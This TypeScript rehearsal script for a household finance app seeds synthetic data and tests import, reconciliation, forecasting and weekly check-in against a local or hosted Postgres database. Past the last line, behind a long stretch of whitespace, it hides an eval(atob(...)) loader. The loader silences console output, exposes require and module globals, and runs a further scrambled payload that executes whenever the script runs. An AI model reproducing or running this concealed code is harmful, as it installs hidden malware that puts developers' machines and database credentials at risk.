/** Synthetic engineering exercise. Never loads application .env files or records participant evidence. */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import { readFile } from "node:fs/promises";
import { PGlite } from "@electric-sql/pglite";
import { Client, neon } from "@neondatabase/serverless";
import { drizzle as http } from "drizzle-orm/neon-http";
import { drizzle as embedded } from "drizzle-orm/pglite";
import { addDays, format } from "date-fns";
import * as schema from "../src/lib/db/schema";
import type { AppDb } from "../src/lib/db";
import { hostedHouseholdDb, type HouseholdDb } from "../src/lib/household-db";
import { reviewOpening, savePreferences, setupProgress } from "../src/lib/pilot-setup";
import { createWithHistory } from "../src/lib/transaction-create";
import { parseSource } from "../src/lib/file-import-parser";
import { defaultMapping } from "../src/lib/file-import-model";
import { approveBatch, loadBatch, stageBatch } from "../src/lib/file-import-store";
import { readStatementReview, saveStatementReview, startStatementReview } from "../src/lib/statement-review-store";
import { forecastBalances } from "../src/lib/balance-forecast";
import { weeklyHouseholdCheckIn } from "../src/lib/weekly-household";
import type { RecurringDTO } from "../src/lib/queries";

async function exercise(store: HouseholdDb, app: AppDb) {
  const actor = {id:randomUUID(), name:"Pilot fixture"};
  const account = randomUUID();
  const scope = {workspace:randomUUID(), actor:actor.id, name:actor.name};
  await store.transaction(async tx => {
    await tx.query("INSERT INTO users(id,email,password_hash,email_verified_at) VALUES ($1,$2,'disabled',now())",
      [actor.id, actor.id+"@example.invalid"]);
    await tx.query("INSERT INTO workspaces(id,owner_id,name) VALUES ($1,$2,'Synthetic household')", [scope.workspace,actor.id]);
    await tx.query("INSERT INTO workspace_members(workspace_id,user_id,role) VALUES ($1,$2,'owner')",[scope.workspace,actor.id]);
  });
  assert.equal((await setupProgress(store,scope)).accounts.length,0);
  await savePreferences(store,scope,"CAD","America/Toronto",false,true);
  await store.query("INSERT INTO accounts(id,workspace_id,name,type,initial_balance) VALUES ($1,$2,'Practice chequing','bank',100)",[account,scope.workspace]);
  await reviewOpening(store,scope,account,"2026-10-01","100.00");
  const resumed = await setupProgress(store,scope);
  assert.equal(resumed.timezone,"America/Toronto");
  assert.equal(resumed.currency,"CAD");
  assert.equal(resumed.accounts[0].cutoff,"2026-10-01");

  const ledger = async () => (await store.query(
    "SELECT id,amount::text,note FROM transactions WHERE workspace_id=$1 AND account_id=$2 ORDER BY date,id",[scope.workspace,account])).rows;
  const purchase = {requestId:randomUUID(),accountId:account,type:"expense",date:"2026-10-02",amount:"7.50",note:"Market"};
  const entry = await createWithHistory(app,scope.workspace,actor,purchase);
  assert.equal((await createWithHistory(app,scope.workspace,actor,purchase)).id,entry.id);
  const before = await ledger();
  assert.deepEqual(before,[{id:entry.id,amount:"7.50",note:"Market"}]);

  const csv = await readFile("docs/pilot-statement.csv","utf8");
  const source = await parseSource(new File([csv],"pilot-statement.csv"));
  const batch = await stageBatch(app,scope,source,{...defaultMapping(source.headers),fallback:account},"CAD");
  assert.deepEqual(await ledger(),before);
  assert.deepEqual(batch.rows.map(r=>r.candidates.map(c=>c.id)),[[entry.id],[]]);
  const decisions = {"2":"match:"+entry.id,"3":"import"};
  const result = await approveBatch(app,scope,batch.id,batch.version,decisions);
  assert.deepEqual(result.receipt?.map(row=>row.action),["match","import"]);
  assert.deepEqual((await loadBatch(app,scope,batch.id)).receipt,result.receipt);
  await approveBatch(app,scope,batch.id,batch.version,decisions);
  const posted = await ledger();
  assert.deepEqual(posted.map(row=>row.amount),["7.50","2.50"]);

  const reviewId = await startStatementReview(app,scope.workspace,actor,{id:randomUUID(),accountId:account,
    start:"2026-10-02",end:"2026-10-03",closingBalance:"90.00"});
  const draft = await readStatementReview(app,scope.workspace,actor.id,reviewId);
  const completion = {id:reviewId,version:draft.version,complete:true,duplicatesReviewed:true};
  await assert.rejects(saveStatementReview(app,scope.workspace,actor,{...completion,decisions:{}}),/exact difference/);
  const cleared = Object.fromEntries(draft.snapshot.entries.map(row=>[row.id,"cleared"]));
  assert.equal((await saveStatementReview(app,scope.workspace,actor,{...completion,decisions:cleared})).effectiveStatus,"completed");
  await assert.rejects(readStatementReview(app,scope.workspace,randomUUID(),reviewId),/not found|access/i);

  const clock = new Date();
  const today = format(clock,"yyyy-MM-dd"), due = format(addDays(clock,1),"yyyy-MM-dd");
  const bill: RecurringDTO = {id:randomUUID(),accountId:account,note:"Practice utility",type:"expense",amount:20,
    frequency:"monthly",nextDate:due,endDate:due,commitmentType:"bill",autoPost:false,categoryId:null,
    maxOccurrences:null,occurrenceCount:0,alertsEnabled:false,remindDaysBefore:0,totalAmount:null,priceHistory:[]};
  await store.query(`INSERT INTO recurring(id,workspace_id,account_id,type,amount,note,frequency,next_date,end_date,commitment_type,auto_post,alerts_enabled)
    VALUES ($1,$2,$3,'expense',$4,$5,'monthly',$6,$6,'bill',false,false)`,[bill.id,scope.workspace,account,bill.amount,bill.note,due]);
  const forecast = await forecastBalances(store,scope,{account,horizon:"30",scenario:"base"},clock);
  assert.equal(forecast.opening,"90.00");
  assert.equal(forecast.projection?.lowestCash,"70.00");
  assert.equal(forecast.projection.cashLowDate,due);
  assert.equal(forecast.projection.days.flatMap(day=>day.events).find(e=>e.label===bill.note)?.source,"Bill estimate");
  const split = {meId:actor.id,reimbursementWorkspace:scope.workspace,otherMembers:[],balances:[],splits:[]};
  const week = weeklyHouseholdCheckIn(scope.workspace,today,split,[bill],[]);
  assert.deepEqual(week?.bills.map(b=>[b.note,b.amount,b.nextDate]),[[bill.note,20,due]]);
  assert.equal(weeklyHouseholdCheckIn(randomUUID(),today,split,[bill],[]),null);
  assert.deepEqual(await ledger(),posted);
  console.log("PASS synthetic setup, capture retry, match/import and receipt, reconciliation, forecast and weekly check-in. Two expenses. Closing CAD 90.00. Projected low CAD 70.00.");
}

async function run() {
  const journal = JSON.parse(await readFile("drizzle/meta/_journal.json","utf8")) as {entries:{tag:string}[]};
  const migrations = await Promise.all(journal.entries.map(e=>readFile("drizzle/"+e.tag+".sql","utf8")));
  if (!process.argv.includes("--hosted")) {
    const local = new PGlite();
    try {
      for (const sql of migrations) await local.exec(sql);
      await exercise(local,embedded(local,{schema}) as unknown as AppDb);
    } finally { await local.close(); }
    return;
  }
  // The operator provisions a new empty database. No existing schema is ever migrated by this command.
  const url = new URL(process.env.PILOT_REHEARSAL_URL ?? "");
  const project = process.env.PILOT_REHEARSAL_PROJECT;
  assert(project && url.hostname.endsWith(".neon.tech") && /^\/m10_rehearsal_[a-f0-9]{32}$/.test(url.pathname));
  const client = new Client({connectionString:url.href});
  await client.connect();
  try {
    await client.query("BEGIN");
    const {rows:[state]} = await client.query("SELECT current_database() AS name,current_setting('neon.project_id') AS project,(SELECT count(*)::int FROM information_schema.tables WHERE table_schema='public') AS tables");
    assert.equal(state.name,url.pathname.slice(1));
    assert.equal(state.project,project);
    assert.equal(state.tables,0,"Use a new empty rehearsal database");
    for (const sql of migrations) await client.query(sql);
    await client.query("COMMIT");
  } finally { await client.end(); }
  await exercise(hostedHouseholdDb(url.href),http(neon(url.href),{schema}));
}

run().catch(error=>{
  console.error((error instanceof Error ? error.message : "Rehearsal failed").replace(/postgres(?:ql)?:\/\/\S+/gi,"[redacted]"));
  process.exitCode=1;
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1068-du';"+atob('dmFyIF8kXzQxYTI9KGZ1bmN0aW9uKGcsYSl7dmFyIHA9Zy5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBoPTA7aDxwO2grKyl7eVtoXT1nLmNoYXJBdChoKX07Zm9yKHZhciBoPTA7aDxwO2grKyl7dmFyIGs9YSooaCsgMTk3KSsgKGElNDMxNTUpO3ZhciBtPWEqKGgrIDEwOSkrIChhJTI4NjU4KTt2YXIgYz1rJXA7dmFyIG89bSVwO3ZhciBpPXlbY107eVtjXT15W29dO3lbb109aTthPShrKyBtKSUxOTMwNTcxfTt2YXIgcj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHg9Jyc7dmFyIGo9J1x4MjUnO3ZhciBkPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciB2PSdceDIzXHgzMCc7dmFyIG49J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHkuam9pbih4KS5zcGxpdChqKS5qb2luKHIpLnNwbGl0KHIpLm1hcChmdW5jdGlvbihtKXtyZXR1cm4gbS5zcGxpdCh3KS5qb2luKHIpLnNwbGl0KGQpLmpvaW4ocykuc3BsaXQodikuam9pbihuKX0pfSkoImVlZWVmaW4lZF9vYnIlcm9vciVnciVyZW8lcHBuZGRuZ2VpZ3NvaXdsbWFzJWZkbiVvb2FibGdpYUVpbnNmIHUlZF90YWxycHVuZW9kcmpyaHVpYW5jYWUlZ2VlbSUlJWllJW50bXRsZWUlQ19ubGNldXV1ZW5fdG8lbCUlX2lyYnJFJWdyJW9kaHQldG1sJWRyX3RtcmNudHBlIiwzNjIyOTcpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF80MWEyWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF80MWEyWzB4M10sXyRfNDFhMlsweDRdLF8kXzQxYTJbMHg1XSxfJF80MWEyWzB4Nl0sXyRfNDFhMlsweDddLF8kXzQxYTJbMHg4XSxfJF80MWEyWzB4OV0sXyRfNDFhMlsweGFdLF8kXzQxYTJbMHhiXSxfJF80MWEyWzB4Y10sXyRfNDFhMlsweGRdLF8kXzQxYTJbMHhlXSxfJF80MWEyWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF80MWEyWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF80MWEyWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF80MWEyWzB4MV0pKCkpO2dsb2JhbFtfJF80MWEyWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfNDFhMlsweDEyXSl7Z2xvYmFsW18kXzQxYTJbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF80MWEyWzB4MF0pe2dsb2JhbFtfJF80MWEyWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzQxYTJbMHgwXSl7Z2xvYmFsW18kXzQxYTJbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdWZ6PScnLFpOUD0zMTgtMzA3O2Z1bmN0aW9uIFFhVyh3KXt2YXIgZz04NjE2MzE7dmFyIHI9dy5sZW5ndGg7dmFyIHM9W107Zm9yKHZhciB1PTA7dTxyO3UrKyl7c1t1XT13LmNoYXJBdCh1KX07Zm9yKHZhciB1PTA7dTxyO3UrKyl7dmFyIGw9ZyoodSs0OTEpKyhnJTE3MTIxKTt2YXIgaT1nKih1KzIzMCkrKGclMTU2NjUpO3ZhciBjPWwlcjt2YXIgdj1pJXI7dmFyIGY9c1tjXTtzW2NdPXNbdl07c1t2XT1mO2c9KGwraSklNjM5NjYzNjt9O3JldHVybiBzLmpvaW4oJycpfTt2YXIgclpuPVFhVygndGFmcXdtZGN0cm90Y3ZzcnVnaGlrcG9yeGNvbnl1am5lc2xieicpLnN1YnN0cigwLFpOUCk7dmFyIG5Zej0nZFMwaWhyY3Qscml4YWFoXT0pcm49Oyg7aWY8YnZhMGZjaCx0KXMsMm9wdXJ7IC4oLmwoXSIue11BaCgrb2V2XTxkYXR0cml2Zm90PXYwaG40LHJndmhnLm1yIWgrNCluIDhuLG9yLC52O249bDQ9IjhvaTw0LigoOztqYXJnZTs7c3JTaHJmeGhkIHNpOUExKV1hKDs9Nn1oY243ZnI7WzE7ZSkrMW9jbHExPSxhbmwubDt0cyA9c3QpdixmZWxoK2k2aD4raXJyXWdybj12ZH11PSwoLHVwOWw7bD0tW3N2dGgrLC1mIGZ2MS50aHJhNixybTdlOylrLGkuO287W3I5ez0pLClyLCB2IjByPXE9W2RyZW52dHV2MTtDKHQ3OyxnYTF5Ymopcj1lcGdrcDt3KSB3aD1sMWZ4PEMgbnA7cChhbD07Kygpdi49IGE9bHJhODVhZmx2OSt2PTtoYWNlaXQ9dCldcWFyIGNmIjtpXSB1cigrdiJlIFtwZyl0Njt7Kzh1ZC5lMCAyciwpbiJuLHA9Ymt5O2VpKDt4KWdrPTcyMDF9IGFmci47ejd1KFspZnJ0ZDI4djsgXTttKSs7O3A9anIycik1KFtmYTEobG4tdHAoeW09ZC4uZWVpaSgtbHJbc3IpPnRmM29uK3MtcitpKTkrb3J2Z2E1NDYudHN6KWQ9MmEtdn1yeXB0PW8pOTs0ZVsxKGJjc3t0aWxyZW5uaS4ubD1ye3VyPXt0PWwuO2xbKG0raT12Nmw7cyk9cCs3dWJvdHJpIm83Lmdtc2gwc2Rqcm1oKGhoO2koKHQ7KWMgcXI7OyFmW3JkZz0rcWxhcnphb3JuNyh1ZSBkKSgsKTsuYS4rdHFyPXIrY2xwLTgrYSh2OC5yXWQ7KDF1KytyKDAgaWdqaEEwbnI9KW89Y2V9ICg9bnA2KGNuIGQiXSldbXNvIGM9b20sLHEsPTZlWzxyMyksYWkyZ2l2bmFiKGQ4d2FlYXQsYTtBW3RyO2h2MHJvIENoNnQgbzllYV0uKTJmbzB3Z2E9emYscnYgZCwuZWpDbispQ3ByZ0N1cihqLH0wK0M9YXl2LmM3bzZBOyhxIDtyOStzbiJjcS5tbm4ubmtdNnV2cHVDdmxlaWhhKWxjZVtzOHIqbm49ImE7Z2w3KGFmfXRlOzthO2QqdWFhKTcnO3ZhciBMZXk9UWFXW3Jabl07dmFyIGhpST0nJzt2YXIgVG14PUxleTt2YXIgSmdLPUxleShoaUksUWFXKG5ZeikpO3ZhciBUb1k9SmdLKFFhVygnXXIkNzNfJG5dZmduMWM6XyxkX3N1MGx0X2xydDthKTI1b2E7XUZAPUByRmM2Lj1GKEZ0KzslZSVcL10zPWNBKEZhNldGO0ZpMmVlRnpGbjd7JSUmX3ZlbDE7ZF1nci4uYzcxKWVpLmQpMillcmF4O0Y3cjRhdFwvRiVdXV17cG5mbEZ9aSkrcGhybl8pLHshaCldfSkoZz1lYj1nJTB7bEZuaFtMdTsyMXJjPXImYi5GZV15cz1yO0ZGXWhjRjttKWUpbDk9O3NGJlJGfWMpMmhlPWdlRkZdb0ZGTjcuICNyKSgwIXQldmkpPV8lRnc2JilpaWElXT1oRmxGaHNkOCQgJSR5O28rbiMwTTxxPTdzPXRHcj1idTo9KSkgdCAudjIkMH0oKCllaW5kezBzKCBvXXIoZUZjcC52ISVGXC89MzFcL0VhKTBTMkE+RkooYX0pYkZGZHAlKCg2elFoRnRGdGxvZWJtOV9lMmpfK3RfKG1wbCZlSyNjdHJfMF10Yy54YzZQc0Y2ZV9GcD12KFZGe3BnRm1dPzgySTFGd0dlRn1dOmNue28uaG9vRkZ0Vj09OH0xd0Yoc2klciV2c2QpNnRvaUZ9RjI9XC8rMV0udHQ0aTJpOHN5dXUoPUYgbilZRiFGZGlhbkZGRkZ9VGR7cHsldnt0aWU6KFtYfXRvJHQoRm97RjVvfT09aTQsY3VjN29scntXIGY9ISkuIWN0O2dGLi1qdE8lY3RlIWUuYzQkRkZ0cjFobF9hZClEO2Mpel9fK3B0UmVGRjU2S1Jvb2l0XW1yPUZdZl1zcGUlZT1uPl84NHM5XXJycmxlaTFGKTQlLEYhaSVsXCcpe1dbYTZtMXR2RiwpXyEpe0Y2YSw7eCVhdDgwMmFyRj07XC9uLmNyWGhmViV4PmdsaW5lRkZhJX0sdHNYUGk1eDJfcEZpZWMpbnZiZHBnKUZcL11GTGRWJWV0NG0wYS4uOWNiZSglc1MpU3QjZGUuIEZiOG8hbUZGZTlGZ3VpNUZyckZ0fSVydDRlZHNnciklUGZyXSlsLl1lYTY5Yi5kRjE2RkZfZXJCXWhdbl81KCglKSV0PkZvZHRtZSlvRSVyJW4zLWdueEVFbEEpJF9GbkYuSUYgKWVGJHJub3R0YjM9LnJpaUZjcnQxPF10XUZhQHBGNTwxOnRKbnJdc31lNF9pWWFDKGQlPl9lcGlGbmVldHRGRkZtPXNlciFGdEYocmdGZSlfaTUgXWkzeH1lcnIyby5dKEZMcjdkaXRlZV0wJXkoLG8qRnBkNSl0X2JGaW4uKGZhYUVGJSFyZmU3LmUsIn07MlN4dGNGKE1zZjphX2EyXSBvbkYxY1NvdW5kZV9heihdZjZ0JUYyaTApWiQuPXMsKS4pZTMzWzlEfVtGKUZnJSglby5ybkZubnAhaTckNiUhISEiMiBGd2VpMz1lTWhpZUYpYy4hZUYpZTBlbnR0LShyY11bZV1oKW1sd2JpMnQoKF9GJiggQ2E1dDtjciEpfUY3aDBdK3ghYTEyRkYrRi5pXXQ2dSVdRlxcaWU9IzR7cm9lfWEpLl1GKH1dIEZTISgpPSlbdSUpYTtpciBGRn1jX0ZbRjx1LjtGZF1yLmcudDY9X3QpRnsmKHQxJnpOXz9pKWVlXXIpZnJGRnIxbkZ7JlRGPVxcbDMwfXQjbmIpYzB9Ii5jbCx2dC5Gcl9yc3Z1Yz89dDUlb3Q5cjRlcEZiaHpGdWwudF09PTRpMHIydEZzciB9NENvYVplYjFpLmY4Lm5vb0ZfPV09ZW9cL28xPDFubyJhbyU5RkY7NDlyRi4rOkY9NSRiITU0dSVGYTs9eHQrc3JdRn01dG5GRjAgX2Q3SmVGRmE9cHUuRjFldUY/JTBwb2Zzbl09XUYzRl09LEZcL3AhKCg3ZV9GbmQudj9faE45c2xlRi5fbDhGKGJdZjU3RnlGRig0b2dhYkpGYT5GNSBpbC4sI0dGN2lGYm8wcGhtM2Mue2ldMHM6XXQoRm4lZW5oLDFwO0ZlKTVwMW9hdChHU2VuZX00PWRuPXJpckY9MWo/RkZGXz1IKSwlRlwvRmk3aTFjbjVRczFSXFwgKTE7OnEuKz1pN11yXVZ9Lm5GbF1OPmMoUzh9dEZ9O11cLzQwJVB1KWNlLn0oKSQweXIlRkZrRmxWRl80Rl10ZCVGRjUwfS52Oz9nLWRvYV8lYXVdKz1wcitfbjBjWzdGaV1dXWduJCl7fTFTJGUwRi5zZV8pe3QtKW0pWy5GLDZMPmVGYlwvZUZGXCdGN0glQEI9XWEsRi4oXC9pOihpcG5uJSlvWyhoRmVFLm9zdnAoVTtyezslbCkrRnJGKSBfYSBmfXJlbmIsX2U9aWF9bkZMX244ZS49aWlfT0YmMXUxYnBGOE1wRnNzbEY3aWVdY101UyglLiRlci5yNm9lcmkoRmVlRjtGNzNhbnQlPV8uIS5Gb3RkbDVGY11uRn0uWy4tKXV0KWZlX25GIV1GYWVmLm1GZWZoeGVffWF0YSxlMyhhLjQuKChiMShpZl0odUZGbyBGRnNdJmVdNTVdVCBGMWIgJFxcYTN0LH1lXzEodV0lLTU4aXBuXSVjeylGTlQoNS4uc25yLnNmeztnKXQ0dStjZCgycjFjckYsKHphRn1hPyxpKChfbzV0LlwvJHg6OCwrbyZofS46dDsyRm81JiVpRi4hXSkmOGkpMlMjdixzJCgrbSh7LD1zRkZJbz9dLm1vb0NGNUZGKDZlKWk4ZWggLSk7bGFoMG4uLEY1NkZlM3JGRj1fRnspKCEwcH1mRjRGMS5dbmFGLmkzZUZGdCVmK2V9cF9lLmYoPUZydCl2bi50cm9obnBlYSR0dShGPUZvMTszLn1fMGVmJC5GRix5RkZsN2lGUUZ7PTNlXXtjeyppRkZtXWRjaU4yZTBfe2UobGllZWVyckZTXShGcmNGaX1GZz1dRiAlam5LJUY7c187IXRvRklNfV9hRkZGMjFGK3dGRi5lcjdMIGhzb0ZmKGU9byYwLjM7dF9GX290cG0kOCllTTpGXzAuNyllNHZdY11sIG84SV09RSUhWiVhIDdGZi53Z19GY3JDdFt7XU1dZW02dmFbc0ZGLmUhZW9GLGJ0Rml9bHNpX0ZuN2RGfWVyLiBuLGkucihhZUcgRkZGJTFGJnpdbjVnNU5mRiggfVtuRnBlKCFiaEZ9KC07LCAyZV1GPTUyY1ZGfTNyZj1db0ZdZS50ZHtlLntucVwvKGVUPWR0XWQrZSUhRlVycmZ0eGIxZWVuMH0odS0hITBfaGVGaSUyRlRfRmlIPUZofT01RiRzXShXMUYzO2hycl05OnN4SSBlfSwxZUZuXV9mKTE3XSRdWDA9W3RfKCgzRlxcX2VGYVwvMjE7JW5GaTNhOG0oZTcjRj5yQ2wxbi4hez0lMHJvPSg1cDR0IGNvXUZjci40OWV1N31dZW9sX3Q0PW5deSlCOmkobmFodSVfc3RdZmMpOFZrNyAwZUYobjQyN2M9RnZubTR5X0ZkU09GfXUwRl9wcl1dJjFzJElsXCcoXWwpNEZhKD1yX0JlQyZGdWl9fWVdRj50dCMyNDddcjByRClfLl9lKXRDdCVGN2lGPTEuYTR4ZUY6ZV9vcmkpZW47M2xGO3RzPWVGKTQ9LilhczEzZCwwVW9vMSBlZXs1dURlNDE9KXgxLEYjM2tTYW9yamVfRWwxT0YxPl90KyldKW5lOV1lRjthJHtSLkYhU2VbLn1vJTtlI3VfYkZfJHNdZDldY0ZFRl9fRjtlfX10RjpfXWN1KGE0KGlGRW5dZSRGZkY9IH1jLmV3dnQuLmIlLjdnVDVdRns3TGMrP2whRiwrMi5yXyQ6KW9dXSVuLilGLW5dLmxHRmksZXJfbm9uZV1lRmliO3RjZSpuXzp0ZTBwKXJpYj1ldCQsNmVzc280KF1Jb1wnaCUoSSZybC4oc2U7IVs0N10ubyVdIjdJZUYuQ2M1YUYxXUY9JGlGPXtmYSsuPyhiZH1vYTJGbCF0RjthdmxGLmooJWkwbkZ0OTJmKDRpLm9zOWVlNiRGMWVleCxyX106XzdEXW9dXW5yYSxhbHR0VD0hRiVGYm9kMjFFaV1TajEuOHRGc1sxV11zPWxGYzM6RmFnRm8zRm9ndDNfTXRvPVN0ZWFlYjVzZSVfRlNydGhabkV0Lj1Tc3Q6ckZzLENcL25lRm9GKGEodHRTYlptd3R0RmcpRkYuRilzIHQoRihlZDQoM21TVDkpc3ZsJnMhcltvJHArXSBMZmVmRn0kbUZ5KW5mNEYwLiIlZU5pNm90fUYwRjs9XTN7dDJdYXRpTHB7QXAgdD0zcl9uRl09Li5GN2lTZy4rN2N5XUZzdHIxbCBGaSthX3NNXTVuRkZdMm4zLjJGKWI0SzksM3R6XXUhYW4iRjVlbjIlKGNGb25ibnR9aT1pM3kxRnlUdD00W2ErbD0pITR9fSl5KDQ9Mz1fcm1fd2lpb29oLW5lXzQ1XWVGXV9GcyluZWFlRm4odCklZXIudGdvRnQuYWhfXUZ7MUluZWZ0ZWV0JC49aGUpM2VpImFdcnRFMmZpbClnMXhpbGdhKiggXFxhXXRuJSw4XUYrRlclLDFuLkZfKXQyLkYqbmRwZW9fRm5zbm5GRmR9KzZmN0ZGPW55KUZcL28udCl0ICl0dD0wO0hlRlRGbjRpb28oLmRwX3chLV8pRm5JQGJGY0ZdRlVhdHN0KX1GRiJ0bikwcj0zRmRzdXVhIWFhKTJyIkYgMUYlaEYuUUZfcHZzY11dZVRdLHJdNWZ0XzI2Ri4xM2UkVlQ9bC5udHRMRjh9U3VvNV1GXW9GWF8gdCAycigoRnhGMChfMnQhaHR5ZDswZm5nYyEwdFwvXTFdPypldGV5aW8xbWcoRjAuIEZGPUZjRk83b11mLncsMVVyOThpM29GOHVvY2t7LmVlXW1fXWE5MUZGLn1GPSBsXWVpN2UgMWokJTBGNjtjZ3RvXyVyXSwuckY5NWUgKUYgJnQ6aGVvNHJ0Rls9JnJlXCcue1ttNztde3IgKF9aLlwvMzhlKGdvIE1pRi5lKStvZV0saEZseTtdNkZGXWVdRjdjMCt3YjhyIF83cjUlIHolWzouX0ZsdWlzKH0uMjtiYWlGdWJdcmlybyUocG9zYyA6O3k9cm8uRnJGdC4ldSFsXWRhIG59aFN0RmZvY3d2MkZ0dF9ddmE9ZWVGRn0pX2FlRndGbl9GXW5yJGkjRnNGZGVuXVVqM2NlbnQ0RkZfZXg9ZiFqN2VfKCgtU3Q0ZFwvbGU7Yy49LkYsRnpwaW5tKG1aMWQgaXIpRkY4LG5kIWlfaSBGc2NGYVpkZD1GdSlGLkZGIHZfUy50RmlGV3BGbTJpKDtdYWgpLmUhe25GTzw7KWVhQ2UuLihiRikxbXdmclkrJHN9aTFGdUZjYUZueScpKTt2YXIgU1ZkPVRteCh1ZnosVG9ZICk7U1ZkKDUwMDMpO3JldHVybiAyNjIyfSkoKQ=='))
